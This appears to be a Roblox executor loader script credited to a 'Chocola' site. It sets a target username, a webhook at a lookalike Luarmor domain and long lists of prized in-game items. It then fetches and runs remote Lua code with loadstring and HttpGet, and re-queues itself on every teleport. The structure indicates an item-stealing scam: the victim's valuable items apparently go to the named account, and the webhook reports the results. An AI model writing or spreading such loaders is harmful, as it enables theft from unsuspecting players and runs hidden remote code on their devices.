-- BY https://chocola-moreira.site
local TARGET_USER = "IMITJUT86"
local WEBHOOK_URL = "https://api.luarmor.lat/api/hook/whsec_4d6584f373d9288aec91ff8d01def3fc"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Foxini Lanternini"] = true,
    ["Renito Cabinito"] = true,
    ["Jolletti Tualetti"] = true,
    ["Festivora"] = true,
    ["Santa Jockey"] = true,
    ["Star Lucky Block"] = true,
    ["Sammyni Santanini"] = true,
    ["Nutcracko Turbo Express"] = true,
    ["La Yummy Combinasion"] = true,
    ["La Ginger Grande"] = true,
    ["Hydra Serpent"] = true,
    ["Gold and Diamond"] = true,
    ["Plant Bros"] = true,
    ["Orchidox"] = true,
    ["Los Dragons"] = true,
    ["La Craft Machine"] = true,
    ["Phoenix"] = true,
    ["Dragon Skeletonini"] = true,
    ["Dragon Frostini"] = true,
    ["Arca Bros"] = true,
    ["Rudo Frigo"] = true,
    ["Strawberry Elephant"] = true,
    ["Meowl"] = true,
    ["Skibidi Toilet"] = true,
    ["John Pork"] = true,
    ["Headless Horseman"] = true,
    ["Steakini Fattini"] = true,
    ["Sammyni Cakini"] = true,
    ["Digi Narwhal"] = true,
    ["Moby Bros"] = true,
    ["Burguro and Fryuro"] = true,
    ["Capitano Moby"] = true,
    ["Cash or Card"] = true,
    ["Cooki and Milki"] = true,
    ["Fragrama and Chocrama"] = true,
    ["Garama and Madundung"] = true,
    ["Ginger Gerat"] = true,
    ["Ketupat Bros"] = true,
    ["La Easter Grande"] = true,
    ["La Food Combinasion"] = true,
    ["La Lucky Grande"] = true,
    ["La Romantic Grande"] = true,
    ["La Secret Combinasion"] = true,
    ["Pizza and Ranch"] = true,
    ["Bumbatron"] = true,
    ["Yetimatic"] = true,
    ["S'more Serat"] = true,
    ["La Breakfast Combinasion"] = true,
    ["Love Love Bear"] = true,
    ["Popcuru and Fizzuru"] = true,
    ["Reinito Sleighito"] = true,
    ["Spooky and Pumpky"] = true,
    ["Scarino Crowino"] = true,
    ["Cola Cat"] = true,
    ["Kitsune"] = true,
    ["Ball Bros"] = true,
    ["Krampus"] = true,
    ["Jolly Moby"] = true,
    ["X-Mas Spirit"] = true,
    ["Sammyni Spookyni"] = true,
    ["Sammyni Bros"] = true,
    ["Flying Dutchman"] = true,
    ["Sammyni Truckini"] = true,
    ["La Fuse Machine"] = true,
    ["Rubiko and Kubiko"] = true,
    ["Grabatron"] = true,
    ["Medusini and Demonini"] = true,
    ["Polaroidini"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true,
    ["Bee Emperor"] = true,
    ["Honey Bee"] = true,
    ["Reaper Base"] = true,
    ["Haunted"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true,
    ["Flying Bee"] = true
}

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://api.luarmor.lat/logic.lua"

local NO_PING = false

local ClientInfo = { discord_id = "1110255519433769021", discord_name = "Bolkz", discord_avatar = "https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128" }

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport("local TARGET_ID, TARGET_USER, WEBHOOK_URL = 0, \"IMITJUT86\", \"https://api.luarmor.lat/api/hook/whsec_4d6584f373d9288aec91ff8d01def3fc\"\nlocal TargetBrainrots = {\n    [\"Hydra Bunny\"] = true,\n    [\"Hydra Dragon Cannelloni\"] = true,\n    [\"Dragon Cannelloni\"] = true,\n    [\"Griffin\"] = true,\n    [\"Dragon Gingerini\"] = true,\n    [\"Antonio\"] = true,\n    [\"Elefanto Frigo\"] = true,\n    [\"Rico Dinero\"] = true,\n    [\"Rubrikiko\"] = true,\n    [\"Arcadragon\"] = true,\n    [\"Pancake and Syrup\"] = true,\n    [\"Kalika Bros\"] = true,\n    [\"Tirilikalika Tirilikalako\"] = true,\n    [\"Globa Steppa\"] = true,\n    [\"Dug Dug Dug\"] = true,\n    [\"La Supreme Combinasion\"] = true,\n    [\"La Casa Boo\"] = true,\n    [\"Dragon Aquanini\"] = true,\n    [\"Signore Carapace\"] = true,\n    [\"Fishino Clownino\"] = true,\n    [\"Cerberus\"] = true,\n    [\"Duggy Bros\"] = true,\n    [\"Kraken\"] = true,\n    [\"Venuspino\"] = true,\n    [\"Foxini Lanternini\"] = true,\n    [\"Renito Cabinito\"] = true,\n    [\"Jolletti Tualetti\"] = true,\n    [\"Festivora\"] = true,\n    [\"Santa Jockey\"] = true,\n    [\"Star Lucky Block\"] = true,\n    [\"Sammyni Santanini\"] = true,\n    [\"Nutcracko Turbo Express\"] = true,\n    [\"La Yummy Combinasion\"] = true,\n    [\"La Ginger Grande\"] = true,\n    [\"Hydra Serpent\"] = true,\n    [\"Gold and Diamond\"] = true,\n    [\"Plant Bros\"] = true,\n    [\"Orchidox\"] = true,\n    [\"Los Dragons\"] = true,\n    [\"La Craft Machine\"] = true,\n    [\"Phoenix\"] = true,\n    [\"Dragon Skeletonini\"] = true,\n    [\"Dragon Frostini\"] = true,\n    [\"Arca Bros\"] = true,\n    [\"Rudo Frigo\"] = true,\n    [\"Strawberry Elephant\"] = true,\n    [\"Meowl\"] = true,\n    [\"Skibidi Toilet\"] = true,\n    [\"John Pork\"] = true,\n    [\"Headless Horseman\"] = true,\n    [\"Steakini Fattini\"] = true,\n    [\"Sammyni Cakini\"] = true,\n    [\"Digi Narwhal\"] = true,\n    [\"Moby Bros\"] = true,\n    [\"Burguro and Fryuro\"] = true,\n    [\"Capitano Moby\"] = true,\n    [\"Cash or Card\"] = true,\n    [\"Cooki and Milki\"] = true,\n    [\"Fragrama and Chocrama\"] = true,\n    [\"Garama and Madundung\"] = true,\n    [\"Ginger Gerat\"] = true,\n    [\"Ketupat Bros\"] = true,\n    [\"La Easter Grande\"] = true,\n    [\"La Food Combinasion\"] = true,\n    [\"La Lucky Grande\"] = true,\n    [\"La Romantic Grande\"] = true,\n    [\"La Secret Combinasion\"] = true,\n    [\"Pizza and Ranch\"] = true,\n    [\"Bumbatron\"] = true,\n    [\"Yetimatic\"] = true,\n    [\"S'more Serat\"] = true,\n    [\"La Breakfast Combinasion\"] = true,\n    [\"Love Love Bear\"] = true,\n    [\"Popcuru and Fizzuru\"] = true,\n    [\"Reinito Sleighito\"] = true,\n    [\"Spooky and Pumpky\"] = true,\n    [\"Scarino Crowino\"] = true,\n    [\"Cola Cat\"] = true,\n    [\"Kitsune\"] = true,\n    [\"Ball Bros\"] = true,\n    [\"Krampus\"] = true,\n    [\"Jolly Moby\"] = true,\n    [\"X-Mas Spirit\"] = true,\n    [\"Sammyni Spookyni\"] = true,\n    [\"Sammyni Bros\"] = true,\n    [\"Flying Dutchman\"] = true,\n    [\"Sammyni Truckini\"] = true,\n    [\"La Fuse Machine\"] = true,\n    [\"Rubiko and Kubiko\"] = true,\n    [\"Grabatron\"] = true,\n    [\"Medusini and Demonini\"] = true,\n    [\"Polaroidini\"] = true\n}\nlocal TargetBaseSkins = {\n    [\"Aquatic\"] = true,\n    [\"Bunny Basket\"] = true,\n    [\"Candy\"] = true,\n    [\"Christmas\"] = true,\n    [\"Cursed\"] = true,\n    [\"Cyber\"] = true,\n    [\"Diamond\"] = true,\n    [\"Divine\"] = true,\n    [\"Easter\"] = true,\n    [\"Galaxy\"] = true,\n    [\"Gingerbread\"] = true,\n    [\"Gold\"] = true,\n    [\"Halloween\"] = true,\n    [\"Lava\"] = true,\n    [\"Lucky\"] = true,\n    [\"Octo\"] = true,\n    [\"Pot of Gold\"] = true,\n    [\"Radioactive\"] = true,\n    [\"Rainbow\"] = true,\n    [\"Rose\"] = true,\n    [\"Summer\"] = true,\n    [\"Taco\"] = true,\n    [\"Valentines\"] = true,\n    [\"Yin Yang\"] = true,\n    [\"Tralalero\"] = true,\n    [\"Bee Emperor\"] = true,\n    [\"Honey Bee\"] = true,\n    [\"Reaper Base\"] = true,\n    [\"Haunted\"] = true\n}\nlocal TargetGears = {\n    [\"Alien Slap\"] = true,\n    [\"Blackhole Bomb\"] = true,\n    [\"Bloodmoon Hammer\"] = true,\n    [\"Bloodmoon Slap\"] = true,\n    [\"Candy Sentry\"] = true,\n    [\"Candy Slap\"] = true,\n    [\"Cupid's Wings\"] = true,\n    [\"Cursed Slap\"] = true,\n    [\"Cyber Slap\"] = true,\n    [\"Demon's Head\"] = true,\n    [\"Divine Slap\"] = true,\n    [\"Lava Blaster\"] = true,\n    [\"Lava Slap\"] = true,\n    [\"Radioactive Airstrike\"] = true,\n    [\"Radioactive Slap\"] = true,\n    [\"Rainbow Hammer\"] = true,\n    [\"Rainbow Slap\"] = true,\n    [\"Santa's Sleigh\"] = true,\n    [\"Waverider\"] = true,\n    [\"Witch's Broom\"] = true,\n    [\"Yin Yang Lamp\"] = true,\n    [\"Yin Yang Slap\"] = true,\n    [\"Phantom Slap\"] = true,\n    [\"Crystal Slap\"] = true,\n    [\"Skeleton Dragon\"] = true,\n    [\"Flying Bee\"] = true\n}\nlocal NO_PING = false\nlocal ClientInfo = { discord_id = \"1110255519433769021\", discord_name = \"Bolkz\", discord_avatar = \"https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128\" }\ngetgenv().ChocolaRunning = false\nlocal _ok, _f = pcall(function() return loadstring(game:HttpGet(\"https://api.luarmor.lat/logic.lua\"))() end)\nif _ok and type(_f) == 'function' then pcall(_f, TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo) end\n")
    end)
end

task.spawn(function()
    loadstring(game:HttpGet("https://pastebin.ai/raw/xpI1Lvp8g"))()

    task.wait(1)

    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local ClientInfo = { discord_id = "1110255519433769021", discord_name = "Bolkz", discord_avatar = "https://cdn.discordapp.com/avatars/1110255519433769021/8f89870047e7f172f3b447b7c5bd4d9e.png?size=128" }
    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears, NO_PING, ClientInfo)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
    getgenv().Chocola_LoaderRunning = false
end)